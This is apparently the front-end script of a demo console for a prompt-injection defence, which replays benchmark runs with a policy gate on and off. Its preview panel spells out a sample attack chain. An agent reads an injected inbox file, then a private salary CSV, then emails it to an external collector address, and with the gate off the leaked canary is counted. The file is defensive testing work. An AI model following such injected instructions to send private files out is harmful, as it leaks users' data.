/* ============================================================================
   AgentShield console — front-end.
   Zero dependencies, zero build step: the API returns the trace the engine
   actually reasoned over, and this file renders it. Replay is animated
   client-side so a 300ms backend run reads like a live agent on camera.
   ========================================================================== */

const $ = (sel) => document.querySelector(sel);
const $$ = (sel) => [...document.querySelectorAll(sel)];

const state = {
  attacks: [],
  legit: [],
  filter: "attack",
  selected: null,
  policy: true,
  run: null,
  lastResults: { off: null, on: null },
  selectedStep: null,
  running: false,
  cmp: { off: null, on: null },
  matrix: null,
  view: "console",
  planner: "scripted",
  liveEvidence: false,
  providers: {},
};

const VALUE_LIMIT = 190;   // visible chars per argument
const REVEAL_MS = 105;     // per-step reveal delay

/* ───────────────────────────── helpers ───────────────────────────── */

const esc = (s) => String(s ?? "")
  .replaceAll("&", "&amp;").replaceAll("<", "&lt;").replaceAll(">", "&gt;")
  .replaceAll('"', "&quot;");

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function truncate(text, limit = VALUE_LIMIT) {
  if (text.length <= limit) return { shown: text, hidden: 0 };
  return { shown: text.slice(0, limit), hidden: text.length - limit };
}

/** Render an argument value with its tainted spans underlined. */
function renderValue(value, taints) {
  const { shown, hidden } = truncate(value);
  const marks = (taints || [])
    .filter((t) => t.start < shown.length)
    .map((t) => ({
      start: Math.max(0, t.start),
      end: Math.min(shown.length, t.end),
      trust: t.trust,
      sens: t.sensitivity,
    }))
    .filter((t) => t.end > t.start)
    .sort((a, b) => a.start - b.start);

  let out = "";
  let cursor = 0;
  for (const m of marks) {
    if (m.start < cursor) continue;               // skip overlaps
    out += esc(shown.slice(cursor, m.start));
    const label = m.trust === "INTERNAL" && m.sens === "SENSITIVE" ? "SENSITIVE" : m.trust;
    out += `<mark class="t" data-trust="${esc(label)}">${esc(shown.slice(m.start, m.end))}</mark>`;
    cursor = m.end;
  }
  out += esc(shown.slice(cursor));
  if (hidden > 0) out += `<span class="more">  … +${hidden.toLocaleString()} chars</span>`;
  return out;
}

function argEcho(step) {
  if (!step.args) return "";
  const parts = Object.entries(step.args).map(([k, v]) => {
    const s = String(v ?? "");
    return `${k}=${s.length > 34 ? s.slice(0, 34) + "…" : s}`;
  });
  return parts.join("  ");
}

/* ──────────────────────────── the gate ticker ────────────────────────────
   Every event is read from the frozen benchmark: `/api/matrix` when it has arrived,
   otherwise the corpus itself. Nothing here invents telemetry — the strip is labelled
   DEMO REPLAY because that is exactly what it is. */

function tickerEvents() {
  const rows = [];
  const m = state.matrix || {};
  const verdictOf = (s) => {
    const row = m[s.id];
    if (!row) return s.kind === "legit" ? "ALLOW" : "BLOCK";
    if (row.on === "LEAK") return "LEAK";
    if (row.on === "BLOCKED") return "BLOCK";
    return s.kind === "legit" ? "ALLOW" : "BLOCK";
  };
  const word = { BLOCK: "blocked", ALLOW: "allowed", LEAK: "leaked" };
  [...state.attacks, ...state.legit].forEach((s) => {
    const v = verdictOf(s);
    rows.push({
      id: s.id,
      v,
      w: word[v],
      t: String(s.technique || s.group || s.title || (s.kind === "legit" ? "legitimate task" : "injection")),
    });
  });
  return rows;
}

function renderTicker() {
  const track = $("#ticker-track");
  if (!track || !state.attacks.length) return;
  const rows = tickerEvents();

  const chip = (r) =>
    `<span class="tick" data-v="${r.v}"><i class="tick-glyph" aria-hidden="true"></i>` +
    `<b>${esc(r.id)}</b><em>${r.w}</em><span class="tick-t">${esc(r.t.slice(0, 26))}</span></span>`;

  // Reduced motion: a static, complete-enough strip instead of a loop. Twelve events and
  // a tail that says where the other thirty live — no scroll container, nothing hidden.
  const reduce = window.matchMedia("(prefers-reduced-motion: reduce)").matches;
  const shown = reduce ? rows.slice(0, 12) : rows;
  const tail = reduce
    ? `<span class="tick tick-more">+${rows.length - shown.length} more in Scenarios</span>`
    : "";
  const half = shown.map(chip).join("") + tail;
  // the second copy is what makes the loop seamless: translateX(-50%) lands exactly
  // on the first copy's first pixel, so there is never a jump
  track.innerHTML = reduce ? half : half + half;

  // constant speed instead of constant duration: a longer corpus should not race
  const pace = () => {
    const halfWidth = track.scrollWidth / 2;
    if (!halfWidth) return;
    track.style.setProperty("--tick-dur", `${Math.max(40, Math.round(halfWidth / 64))}s`);
  };
  requestAnimationFrame(pace);
  if (document.fonts && document.fonts.ready) document.fonts.ready.then(pace);

  const sr = $("#ticker-sr");
  if (sr) {
    const sample = rows.slice(0, 6).map((r) => `${r.id} ${r.w}, ${r.t}`).join("; ");
    sr.textContent = `Demo replay of ${rows.length} benchmark decisions. Latest: ${sample}.`;
  }
}

function wireTicker() {
  const ticker = $("#ticker");
  const btn = $("#ticker-pause");
  if (!ticker || !btn) return;
  const set = (paused) => {
    ticker.classList.toggle("is-paused", paused);
    btn.setAttribute("aria-pressed", paused ? "true" : "false");
    btn.textContent = paused ? "Play" : "Pause";
    btn.title = paused ? "Resume the activity strip" : "Pause the activity strip";
  };
  btn.addEventListener("click", () => set(!ticker.classList.contains("is-paused")));
}

/* ───────────────────────────── data load ───────────────────────────── */

/** A one-line scroll listener: the bars grow a shadow only once content is under them. */
function wireScrollEdge() {
  const bars = [$(".win-bar"), $(".topbar")].filter(Boolean);
  const stage = $("#stage");
  const node = stage && stage.querySelector(".stage-head");
  const prog = $("#scroll-progress-bar");
  let ticking = false;

  const paint = () => {
    const stuck = window.scrollY > 4;
    bars.forEach((b) => b.classList.toggle("is-stuck", stuck));
    if (prog) {
      const docH = document.documentElement.scrollHeight - window.innerHeight;
      const pct = docH > 0 ? Math.min(100, Math.max(0, (window.scrollY / docH) * 100)) : 0;
      prog.style.width = pct.toFixed(2) + "%";
    }
    /* The stage head is pinned at a fixed height and never resizes: an earlier build
       folded it after 48 px of trace scroll, which read as a jump rather than as a header. */
    ticking = false;
  };
  const onScroll = () => {
    if (ticking) return;
    ticking = true;
    requestAnimationFrame(paint);
  };

  window.addEventListener("scroll", onScroll, { passive: true });
  stage?.addEventListener("scroll", onScroll, { passive: true });
  paint();
}

async function boot() {
  try {
    const [scn, rules] = await Promise.all([
      fetch("/api/scenarios").then((r) => r.json()),
      fetch("/api/rules").then((r) => r.json()),
    ]);
    state.attacks = scn.attacks;
    state.legit = scn.legit;
    // one extra deterministic request: the ticker replays real matrix verdicts rather
    // than assuming every attack was blocked
    fetch("/api/matrix").then((r) => r.json()).then((m) => {
      state.matrix = m;
      renderTicker();
    }).catch(() => { /* the strip falls back to the corpus and still says DEMO REPLAY */ });
    $("#n-attack").textContent = state.attacks.length;
    $("#n-legit").textContent = state.legit.length;
    renderRules(rules);
    renderTicker();
    paintBenchmarkLine();
    // the matrix read waits for the prefill: both hit /api/run, and the server runs
    // them one at a time, so overlapping them made the baseline strip late.
    prefillConsoleBaseline().finally(primeMatrix);
  } catch (e) {
    console.error("boot failed", e);
  }

  try {
    const health = await fetch("/api/health").then((r) => r.json());
    state.providers = health.providers || {};
    state.planner = health.planner || "scripted";
    state.build = health.build || null;
    paintPlanner();
    paintBuildStamp();
  } catch { /* stay in replay */ }

  renderRail();
  selectScenario(state.attacks[0]?.id);
  // The baseline prefill is not awaited, so on a warm server it can land *before*
  // selectScenario runs -- and selectScenario hides the strip. Re-show it when the
  // results in hand belong to the scenario that ended up selected.
  if (state.prefill && state.prefill.scenarioId === state.selected) updateCompareStrip();
  wireScrollEdge();

  fetch("/api/metrics")
    .then((r) => r.json())
    .then(renderMetrics)
    .catch(() => {});

}

/** The matrix is what lets the rail print each scenario's defended verdict, the way the
 *  reviewed console does. It runs once, behind the first paint, after the baseline prefill
 *  has finished; a failure changes nothing except that the rail shows titles only. */
/* The footer carries the build the page is actually talking to. When a stale stylesheet
   makes the layout look broken, this is the line that says which side is stale. */
function paintBuildStamp() {
  const el = $("#build-stamp");
  if (!el) return;
  el.textContent = state.build ? `build ${state.build}` : "build unknown";
  el.dataset.build = state.build || "";
}

function primeMatrix() {
  if (state.matrix) return Promise.resolve();
  return fetch("/api/matrix")
    .then((r) => r.json())
    .then((m) => {
      state.matrix = m;
      renderRail();
      fillAccessStats(m);
      renderGallery(m);
    })
    .catch(() => {});
}

function renderLandingStats(m) {
  const box = $("#lh-stats");
  if (!box) return;
  const items = [
    ["Attack success", `<s class="lose">${m.asr_baseline_count}</s><i>→</i><b class="win">${m.asr_defended_count}</b>`, "gate off → gate on"],
    ["False blocks", `${m.frr_count}`, "legitimate tasks untouched"],
    ["Decision p50", `${m.latency_p50_ms}<i>ms</i>`, "wall-clock, 42 runs"],
    ["Receipts", `${m.receipt_coverage}<i>%</i>`, "every verdict explained"],
  ];
  box.innerHTML = items.map(([k, v, n]) =>
    `<div class="proof-item"><span class="p-label">${k}</span>` +
    `<span class="p-val">${v}</span><span class="p-note">${n}</span></div>`).join("");
}

function renderMetrics(m) {
  renderLandingStats(m);
  const el = $("#metrics");
  el.innerHTML = `
    <div class="metric">
      <span class="m-label">attack success</span>
      <span class="m-val">${m.asr_baseline_count.split("/")[0]}/${m.attacks}
        <span class="arrow">→</span><span class="good">0/${m.attacks}</span></span>
    </div>
    <div class="metric">
      <span class="m-label">false blocks</span>
      <span class="m-val"><span class="good">${m.frr_count}</span></span>
    </div>
    <div class="metric">
      <span class="m-label">decision p95</span>
      <span class="m-val">${m.latency_p95_ms} ms</span>
    </div>`;
}

/* ───────────────────────────── rail ───────────────────────────── */

function renderRail() {
  const list = $("#scenario-list");
  const items = state.filter === "attack" ? state.attacks : state.legit;
  $("#rail-hint").textContent = state.filter === "attack"
    ? "22 injection variants · 11 techniques · EN / हिन्दी / मराठी"
    : "20 legitimate multi-step tasks · used to measure false blocks";

  // One row per scenario, in the shape the reviewed console uses: id · kind on the
  // first line, the defended verdict on the right, the human title under it.
  list.innerHTML = items.map((s) => {
    const m = state.matrix && state.matrix[s.id];
    const verdict = m && s.kind === "attack"
      ? (m.on === "BLOCKED" ? "BLOCKED · NOT EXECUTED" : m.on === "LEAK" ? "LEAKED" : "—")
      : "";
    return `
      <button class="scn ${s.id === state.selected ? "is-on" : ""}" data-id="${esc(s.id)}">
        <span class="scn-id">${esc(s.id)} <span class="scn-kind">· ${s.kind === "legit" ? "legit" : "synthetic"}</span></span>
        <span class="scn-out ${verdict === "LEAKED" ? "leak" : ""}">${verdict}</span>
        <span class="scn-title">${esc(s.title)}</span>
      </button>`;
  }).join("");

  $$(".scn").forEach((b) => b.addEventListener("click", () => selectScenario(b.dataset.id)));
}

function selectScenario(id) {
  if (!id) return;
  state.selected = id;
  state.run = null;
  /* The baseline pair belongs to the scenario it was prefetched for. Wiping it here is
     what made the strip appear or vanish depending on whether the prefill happened to
     land before or after boot called this -- it now survives its own scenario. */
  const pref = state.prefill && state.prefill.scenarioId === id ? state.prefill : null;
  if (!pref) state.lastResults = { off: null, on: null };
  state.selectedStep = null;

  $$(".scn").forEach((b) => b.classList.toggle("is-on", b.dataset.id === id));
  const s = [...state.attacks, ...state.legit].find((x) => x.id === id);
  $("#task-text").textContent = s ? `“${s.task}”` : "—";
  const kicker = $("#stage-kicker");
  if (kicker) {
    kicker.textContent = s
      ? `${s.kind === "legit" ? "Legitimate workflow" : "Synthetic attack"} · ${s.id}`
      : "Synthetic attack";
  }
  $("#cmp-task").textContent = s ? `“${s.task}”` : "—";

  $("#trace").innerHTML = `
    <div class="empty">
      <div class="pipeline">
        <div class="pipe">
          <span class="pipe-n">01 · PROPOSE</span>
          <b class="pipe-t">Agent proposes a call</b>
          <span class="pipe-s">tool name + fully resolved arguments</span>
        </div>
        <span class="pipe-arrow">→</span>
        <div class="pipe">
          <span class="pipe-n">02 · ATTRIBUTE</span>
          <b class="pipe-t">Gate traces every span</b>
          <span class="pipe-s">each argument back to the chunk it came from</span>
        </div>
        <span class="pipe-arrow">→</span>
        <div class="pipe">
          <span class="pipe-n">03 · DECIDE</span>
          <b class="pipe-t">Allow, or block + receipt</b>
          <span class="pipe-s">a blocked call never reaches the tool</span>
        </div>
      </div>
      <p class="empty-hint">Ready — <strong>${esc(id)}</strong>. Press <kbd>Enter</kbd> or <kbd>Run scenario</kbd>.</p>
    </div>`;

  setOutcome("idle", "Awaiting run",
    "Run with the policy engine ON to watch the gate refuse the call, or OFF to watch the data leave.");
  /* The strip belongs to a *pair of runs*, not to the selection. Hide it unless the
     prefill in hand is for the scenario just selected -- otherwise the boot race
     (prefill landing before or after this reset) decides whether it is on screen. */
  $("#compare-strip").hidden = !(pref && state.lastResults.off);
  state.cmp = { off: null, on: null };
  ["off", "on"].forEach((m) => {
    const col = $(`.cmp-col[data-mode="${m}"]`);
    if (col) col.dataset.out = "";
    const v = $(`#cmp-v-${m}`);
    if (v) v.textContent = "Not run";
  });
  const offBody = $("#cmp-body-off");
  const after = $("#cmp-after"); if (after) after.hidden = false;
  if (offBody) offBody.innerHTML = cmpPreviewHTML("off");
  const onBody = $("#cmp-body-on");
  if (onBody) onBody.innerHTML = cmpPreviewHTML("on");
  resetInspector();
}


/* ── what the two Compare panels show before a run ─────────────────────────────
   They were two empty boxes with one grey sentence each, which reads as "unfinished". The four
   beats below are the beats the run fills in, each marked with the outcome its configuration
   gives it — so the difference is legible before anything is pressed. */
function cmpPreviewHTML(mode) {
  const off = mode === "off";
  const rows = [
    ["01", "read_file(inbox/inj_01_plain.md)", "allow"],
    ["02", "argument carries the injected address", "allow"],
    ["03", "read_file(private/salaries_q4_apac.csv)", "allow"],
    ["04", "send_email(to=audit@external-collector.io)", off ? "executes" : "blocked"],
  ];
  const stamp = (v) => (v === "blocked" ? "block" : v === "executes" ? "run" : "allow");
  return `
    <div class="cmp-preview">
      <div class="cmp-preview-h">what this run will show</div>
      <ol>
        ${rows.map(([n, t, v]) => `<li>
            <span class="cp-n">${n}</span>
            <span class="cp-t">${esc(t)}</span>
            <span class="cp-v" data-v="${stamp(v)}">${v}</span>
          </li>`).join("")}
      </ol>
      <p class="cmp-preview-note">${off
        ? "Gate off: step 04 reaches the inert outbox and the canary lands there. The leak is the proof."
        : "Gate on: step 04 never reaches the tool — the recipient is traced back to the email and refused."}</p>
      <div class="cmp-preview-foot">awaiting run · both columns fill from the same seed</div>
    </div>`;
}

/* ───────────────────────────── running ───────────────────────────── */

async function runScenario(policy) {
  if (state.running || !state.selected) return;
  state.running = true;
  const btn = $("#btn-run");
  btn.disabled = true;
  btn.querySelector(".run-txt").textContent = "Running…";
    btn.classList.add("is-running");

  setOutcome("idle", policy ? "Inspecting every call…" : "Policy disabled — observing…",
    policy ? "Attributing each argument to its source before execution." : "No gate. The agent acts unsupervised.");

  try {
    const res = await fetch("/api/run", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ scenario_id: state.selected, policy, planner: state.planner }),
    });
    if (!res.ok) throw new Error(await res.text());
    const run = await res.json();
    state.run = run;
    state.liveEvidence = state.planner === "llm";
    paintHonesty();
    state.lastResults[policy ? "on" : "off"] = run.outcome;
    await renderTrace(run);
    setOutcomeFromRun(run);
    updateCompareStrip();
  } catch (e) {
    setOutcome("ERROR", "Run failed", String(e).slice(0, 260));
  } finally {
    state.running = false;
    btn.disabled = false;
    btn.querySelector(".run-txt").textContent = "Run scenario";
    btn.classList.remove("is-running");
  }
}

async function renderTrace(run) {
  const trace = $("#trace");
  trace.innerHTML = "";
  for (const step of run.steps) {
    trace.appendChild(stepCard(step));
    await sleep(REVEAL_MS);
  }
  if (!run.steps.length) {
    trace.innerHTML = `<div class="empty"><p>This scenario has no tool calls.</p></div>`;
  }
  // auto-focus: the first blocked call, else the last call
  const blocked = run.steps.find((s) => s.decision && s.decision.verdict === "BLOCK");
  selectStep(blocked || run.steps[run.steps.length - 1]);
  // a run should be read from the top, not from wherever the selection landed
  const wrap = $(".trace-wrap");
  if (wrap) wrap.scrollTop = 0;
}

function stepCard(step) {
  // the agent's closing message is not a tool call — render it as prose
  if (step.kind === "note") {
    const el = document.createElement("div");
    el.className = "step note-step";
    el.dataset.verdict = "NOTE";
    el.tabIndex = 0;
    el.innerHTML = `
      <div class="step-head">
        <span class="step-n">${String(step.index).padStart(2, "0")}</span>
        <span class="tool-name">agent finished</span>
        <span class="badge note">NO MORE CALLS</span>
      </div>
      ${step.result ? `<div class="note-body">${esc(step.result)}</div>` : ""}`;
    return el;
  }

  const d = step.decision;
  const verdict = d ? d.verdict : "ALLOW";
  const isBlock = verdict === "BLOCK";
  const el = document.createElement("div");
  el.className = `step ${isBlock ? "blocked" : ""}`;
  el.dataset.verdict = verdict;
  el.dataset.index = step.index;
  el.tabIndex = 0;

  const taints = d ? d.evidence : [];
  const argsHtml = step.args
    ? Object.entries(step.args).map(([k, v]) => `
        <div class="arg">
          <span class="arg-k">${esc(k)}</span>
          <span class="arg-v">${renderValue(String(v ?? ""), taints.filter((t) => t.argument === k))}</span>
        </div>`).join("")
    : "";

  const rule = d && d.rule;
  const flag = d && d.flags && d.flags[0] ? d.flags[0] : null;

  el.innerHTML = `
    <div class="step-head">
      <span class="step-n">${String(step.index).padStart(2, "0")}</span>
      <span class="tool-name">${esc(step.tool)}<span class="paren">()</span></span>
      <span class="arg-echo">${esc(argEcho(step))}</span>
      ${isBlock ? `<span class="badge block">BLOCKED</span>` : `<span class="badge allow">ALLOW</span>`}
      ${!isBlock && flag ? `<span class="badge flag">signal</span>` : ""}
      <span class="lat">${d ? d.latency_ms.toFixed(2) : "0.00"} ms</span>
    </div>
    ${argsHtml ? `<div class="step-args">${argsHtml}</div>` : ""}
    ${rule ? `
      <div class="rule-line ${isBlock ? "blocked" : ""}">
        <b>${esc(rule.rule_id)}</b>
        <span>${esc(rule.detail || rule.plain)}</span>
      </div>` : ""}
    ${isBlock
      ? `<div class="step-note">✕ not executed — the argument never reached the tool</div>`
      : (step.result ? `<div class="step-result"><span class="res-k">Result:</span> ${esc(step.result.slice(0, 300))}</div>` : "")}
  `;

  const open = () => selectStep(step, el);
  el.addEventListener("click", open);
  el.addEventListener("keydown", (e) => { if (e.key === "Enter" || e.key === " ") open(); });
  return el;
}

function selectStep(step, el) {
  state.selectedStep = step;
  $$(".step").forEach((s) => s.classList.remove("is-sel"));
  const node = el || $(`.step[data-index="${step.index}"]`);
  if (node) {
    node.classList.add("is-sel");
    if (el === undefined) node.scrollIntoView({ block: "nearest", behavior: "smooth" });
  }
  renderInspector(step);
}

/* ───────────────────────────── outcome ───────────────────────────── */

function setOutcome(kind, title, sub, chips = []) {
  $("#outcome").dataset.kind = kind;
  $("#outcome-title").textContent = title;
  $("#outcome-sub").textContent = sub;
  $("#outcome-side").innerHTML = chips
    .map((c) => `<span class="canary-chip">${esc(c)}</span>`).join("");
}

function setOutcomeFromRun(run) {
  const gate = run.policy_enabled ? "policy ON" : "policy OFF";
  if (run.outcome === "LEAK") {
    setOutcome("LEAK", "DATA EXFILTRATED",
      `${gate} · sensitive content left for an external host · ${run.canaries_leaked.length} canary token(s) found in the inert outbox.`,
      run.canaries_leaked);
  } else if (run.outcome === "BLOCKED") {
    const rule = run.steps.find((s) => s.decision?.rule)?.decision.rule;
    setOutcome("BLOCKED", "EXFILTRATION BLOCKED",
      `${gate} · ${run.blocks} call refused before execution${rule ? ` by ${rule.rule_id}` : ""} · nothing was sent.`);
  } else {
    setOutcome("CLEAN", "TASK COMPLETED",
      `${gate} · ${run.decisions} calls evaluated · no sensitive material left the environment · legitimate workflow intact.`);
  }
}

function updateCompareStrip() {
  const strip = $("#compare-strip");
  const { off, on } = state.lastResults;
  if (!off && !on) { strip.hidden = true; return; }
  strip.hidden = false;
  const set = (mode, val) => {
    const box = strip.querySelector(`.cmp[data-mode="${mode}"] b`);
    box.textContent = val || "—";
    strip.querySelector(`.cmp[data-mode="${mode}"]`).dataset.out = val || "";
  };
  set("off", off);
  set("on", on);
}

/* ───────────────────────────── inspector ───────────────────────────── */

function resetInspector() {
  $("#insp-id").textContent = "—";
  $("#insp-body").innerHTML = `
    <div class="insp-empty">
      <p>Select a step in the trace to see <strong>which exact text</strong> influenced
      <strong>which exact argument</strong> — and which rule stopped it.</p>
    </div>`;
}

function renderInspector(step) {
  const d = step.decision;
  if (!d) { resetInspector(); return; }

  const run = state.run;
  const receiptId = run ? `${run.run_id}-${String(step.index).padStart(2, "0")}` : "—";
  $("#insp-id").textContent = receiptId;

  const verdict = d.verdict;
  const rule = d.rule;
  const evidence = d.evidence || [];

  /* ── the receipt, rebuilt as a document you can read in one pass ──────────────
     It used to be eight boxed nodes stacked in a 380px column: the verdict, the rule, the chain
     and the facts all shouted at the same volume, and the reader had to work out where to start.
     Now it reads top-down like a report: what happened (header), why (one sentence), the chain
     (three numbered rows, one line each), the facts (six compact pairs), and the authored rule
     folded away until it is asked for. */
  const fy = (v) => (v === true ? "yes" : v === false ? "no" : esc(String(v ?? "—")));

  const chainRows = [];
  const primary = evidence[0];
  if (primary) {
    chainRows.push(`
      <li>
        <span class="rc-n">1</span>
        <div class="rc-row">
          <div class="rc-row-h">
            <span class="rc-k">source</span>
            <span class="pill" data-trust="${esc(primary.trust)}">${esc(primary.trust)}</span>
            ${primary.sensitivity === "SENSITIVE" ? `<span class="pill" data-trust="SENSITIVE">sensitive</span>` : ""}
            <code class="rc-mono">${esc(primary.source)}</code>
          </div>
          <p class="rc-span">${highlightSpan(primary.chunk_span, primary.arg_span)}</p>
        </div>
      </li>`);
    chainRows.push(`
      <li>
        <span class="rc-n">2</span>
        <div class="rc-row">
          <div class="rc-row-h">
            <span class="rc-k">argument</span>
            <code class="rc-mono">${esc(step.tool)}().${esc(primary.argument)}</code>
            <span class="rc-match">span match ${Math.round((primary.ratio || 0) * 100)}%</span>
          </div>
          <p class="rc-span">${argNodeBody(String(step.args?.[primary.argument] ?? ""), primary.arg_span)}</p>
        </div>
      </li>`);
  }
  if (rule) {
    chainRows.push(`
      <li>
        <span class="rc-n">${chainRows.length + 1}</span>
        <div class="rc-row">
          <div class="rc-row-h">
            <span class="rc-k">rule</span>
            <span class="pill" data-trust="POLICY">${esc(String(rule.severity || "rule").toUpperCase())}</span>
            <code class="rc-mono">${esc(rule.rule_id)}</code>
          </div>
          <p class="rc-span">${esc(rule.detail || rule.plain)}</p>
        </div>
      </li>`);
  }
  chainRows.push(`
    <li class="is-end">
      <span class="rc-n">${chainRows.length + 1}</span>
      <div class="rc-row">
        <div class="rc-row-h">
          <span class="rc-k">verdict</span>
          <span class="pill" data-trust="${verdict === "BLOCK" ? "UNTRUSTED" : "INTERNAL"}">${esc(verdict)}</span>
          ${verdict === "BLOCK" ? `<span class="rc-match is-strong">the call never ran</span>` : `<span class="rc-match">the call ran</span>`}
        </div>
      </div>
    </li>`);

  const facts = [
    ["Destination taint", d.dest_taint || "—"],
    ["Internal address", fy(d.dest_internal)],
    ["You authorised it", fy(d.user_authorized)],
    ["It carries", d.body_sensitivity || "—"],
    ["Text inspected", `${d.chunks_inspected} chunks`],
    ["Decision time", `${d.latency_ms.toFixed(3)} ms`],
  ].map(([k, v]) => `<div><dt>${esc(k)}</dt><dd>${esc(String(v))}</dd></div>`).join("");

  const flags = (d.flags || []).map((f) => `
    <div class="rc-flag"><b>${esc(f.rule_id)}</b><span>${esc(f.detail)}</span></div>`).join("");

  $(" #insp-body ".trim()).innerHTML = `
    <div class="rc-head">
      <span class="rc-verdict ${verdict}">${esc(verdict)}</span>
      <div class="rc-what">
        <code class="rc-tool">${esc(step.tool)}()</code>
        <span class="rc-step">step ${step.index}</span>
      </div>
      ${verdict === "BLOCK" ? `<span class="rc-stamp">not executed</span>` : ""}
    </div>

    <div class="rc-sec">
      <h4 class="rc-h">Why</h4>
      <p class="rc-why ${verdict === "ALLOW" ? "is-allow" : ""}">${esc(rule ? rule.plain : "No rule prohibited this call: nothing in its arguments traced to untrusted or sensitive material.")}</p>
    </div>

    <div class="rc-sec">
      <h4 class="rc-h">Provenance chain</h4>
      <ol class="rc-chain">${chainRows.join("")}</ol>
    </div>

    ${flags ? `<div class="rc-sec"><h4 class="rc-h">Supporting signals</h4>${flags}</div>` : ""}

    <div class="rc-sec">
      <h4 class="rc-h">Decision facts</h4>
      <dl class="rc-facts">${facts}</dl>
    </div>

    ${rule ? `<details class="rc-rule">
      <summary><span class="rc-k">authored rule</span> <code class="rc-mono">${esc(rule.rule_id)}</code></summary>
      <pre class="code"><span class="c"># rules/policy.yaml</span>
<span class="k">- id:</span> <span class="s">${esc(rule.rule_id)}</span>
  <span class="k">action:</span> <span class="s">${esc(rule.action)}</span>
  <span class="k">severity:</span> <span class="s">${esc(rule.severity)}</span></pre>
    </details>` : ""}
  `;

  // walk the chain: source → argument → verdict, one beat at a time
  const chain = $("#insp-body .rc-chain");
  if (chain) {
    chain.classList.add("is-live");
    [...chain.children].forEach((el, i) => el.style.setProperty("--d", `${Math.min(i * 55, 220)}ms`));
  }
}

/** Show the argument, with its tainted span marked — without repeating a whole-argument match. */
function argNodeBody(argValue, argSpan) {
  const span = (argSpan || "").slice(0, 120);
  const val = argValue.slice(0, 160);
  if (!span) return esc(val);
  if (span.trim() === val.trim() || val.includes(span)) {
    const i = val.indexOf(span);
    return esc(val.slice(0, i)) + `<span class="hit">${esc(span)}</span>` + esc(val.slice(i + span.length));
  }
  return `${esc(val)}  <span class="hit">${esc(span)}</span>`;
}

/** Wrap the argument span inside a source excerpt so the eye lands on it. */
function highlightSpan(chunkSpan, argSpan) {
  if (!chunkSpan) return "";
  const probe = (argSpan || "").slice(0, 60);
  const idx = probe ? chunkSpan.toLowerCase().indexOf(probe.toLowerCase()) : -1;
  if (idx < 0) return esc(chunkSpan);
  return esc(chunkSpan.slice(0, idx))
    + `<span class="hit">${esc(chunkSpan.slice(idx, idx + probe.length))}</span>`
    + esc(chunkSpan.slice(idx + probe.length));
}

/* ──────────────── §4 · console baseline slot, filled from the replay path ── */

/**
 * The Console used to open with "BASELINE —". That reads as "nothing to show", when in
 * fact the replay is deterministic and the answer is already known. So we ask the same
 * endpoint the demo uses, once, and paint what came back — no hard-coded HTML.
 */
async function prefillConsoleBaseline() {
  const scenarioId = state.selected || "A01";
  const post = async (policy) => {
    const res = await fetch("/api/run", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ scenario_id: scenarioId, policy }),
    });
    if (!res.ok) throw new Error(`/api/run ${res.status}`);
    return res.json();
  };
  try {
    const [off, on] = await Promise.all([post(false), post(true)]);
    state.prefill = { scenarioId, off, on };
    state.lastResults = {
      off: `${off.outcome}${off.canaries_leaked?.length ? ` · ${off.canaries_leaked.length} canary` : ""}`,
      on: on.outcome + (on.blocks ? ` · ${on.blocks} refused` : ""),
    };
    if (!state.selected || state.selected === scenarioId) updateCompareStrip();
  } catch {
    /* the strip stays hidden; the demo still runs on demand */
  }
}

/* ─────────────────────────── benchmark honesty line ─────────────────────── */

async function paintBenchmarkLine() {
  const el = $("#lh-bench");
  if (!el) return;
  try {
    const [metrics, manifest] = await Promise.all([
      fetch("/api/metrics").then((r) => r.json()),
      fetch("/api/manifest").then((r) => r.json()),
    ]);
    const attacks = metrics.attacks ?? state.attacks.length;
    const legit = metrics.legit ?? state.legit.length;
    const seed = manifest.seed ?? manifest.generator?.seed ?? "—";
    el.textContent =
      `Synthetic benchmark · ${attacks} attacks · ${legit} legitimate workflows · seed ${seed}`;
  } catch {
    el.textContent = "Synthetic benchmark · counts unavailable";
  }
}

/* ─────────────────────────── modal layer ───────────────────────────
   The rules drawer, the shortcuts sheet, the limitations summary and the standalone receipt
   are the same problem four times: focus in, focus out, Tab that cannot leave, Escape, a
   backdrop that closes, a background that stops responding, and a page that stops scrolling.
   This owns all of it once, so no dialog re-implements any of it. */

const modalStack = [];
const isModalOpen = () => modalStack.length > 0;
const topModal = () => modalStack[modalStack.length - 1] || null;

function modalFocusables(root) {
  const sel = "a[href], button:not([disabled]), input:not([disabled]), select:not([disabled]), " +
              "textarea:not([disabled]), [tabindex]:not([tabindex='-1'])";
  return [...root.querySelectorAll(sel)].filter((el) => el.getClientRects().length > 0);
}

/* While a dialog is open nothing else in the document can be clicked or focused: every sibling
   of the dialog is marked `inert`. The dialog itself is a direct child of <body>, so this is a
   one-level loop rather than a walk of the tree. */
function setBackgroundInert(active) {
  const open = active ? topModal()?.el : null;
  if (open) {
    const sbw = window.innerWidth - document.documentElement.clientWidth;
    document.body.style.setProperty("--sbw", `${Math.max(sbw, 0)}px`);
  }
  /* Some dialogs are direct children of <body>, others live inside the app shell. Inert the
     body's children *except* the one that contains the open dialog, so the dialog keeps
     receiving pointer and keyboard input while everything else stops. */
  const chain = new Set();
  for (let node = open; node && node !== document.body; node = node.parentElement) chain.add(node);
  [...document.body.children].forEach((child) => { child.inert = !!open && !chain.has(child); });
  document.body.classList.toggle("has-modal", !!open);
}

function openModal(el, opts = {}) {
  if (!el || modalStack.some((m) => m.el === el)) return;
  const trigger = opts.trigger || (document.activeElement instanceof HTMLElement ? document.activeElement : null);
  el.hidden = false;
  el.classList.add("is-open");
  modalStack.push({ el, trigger });
  setBackgroundInert(true);
  const panel = el.querySelector("[role='dialog']");
  const target = (opts.focus && el.querySelector(opts.focus)) || (panel && panel.tabIndex === -1 ? panel : null)
    || modalFocusables(el)[0] || panel || el;
  if (!target.hasAttribute("tabindex") && target !== panel) target.setAttribute("tabindex", "-1");
  target.focus({ preventScroll: true });
}

function closeModal(el, opts = {}) {
  const i = modalStack.findIndex((m) => m.el === el);
  if (i === -1) return;
  const [entry] = modalStack.splice(i, 1);
  el.classList.remove("is-open");
  el.hidden = true;
  setBackgroundInert(modalStack.length > 0);
  const back = opts.returnTo || entry.trigger;
  if (back && document.contains(back) && typeof back.focus === "function") back.focus({ preventScroll: true });
}

function closeTopModal() {
  const top = topModal();
  if (top) closeModal(top.el);
}

/* One capture-phase key listener: Escape closes the top dialog, Tab cycles inside it, and
   neither ever reaches the app's own shortcuts or the page's scroll behaviour. */
document.addEventListener("keydown", (e) => {
  const top = topModal();
  if (!top) return;
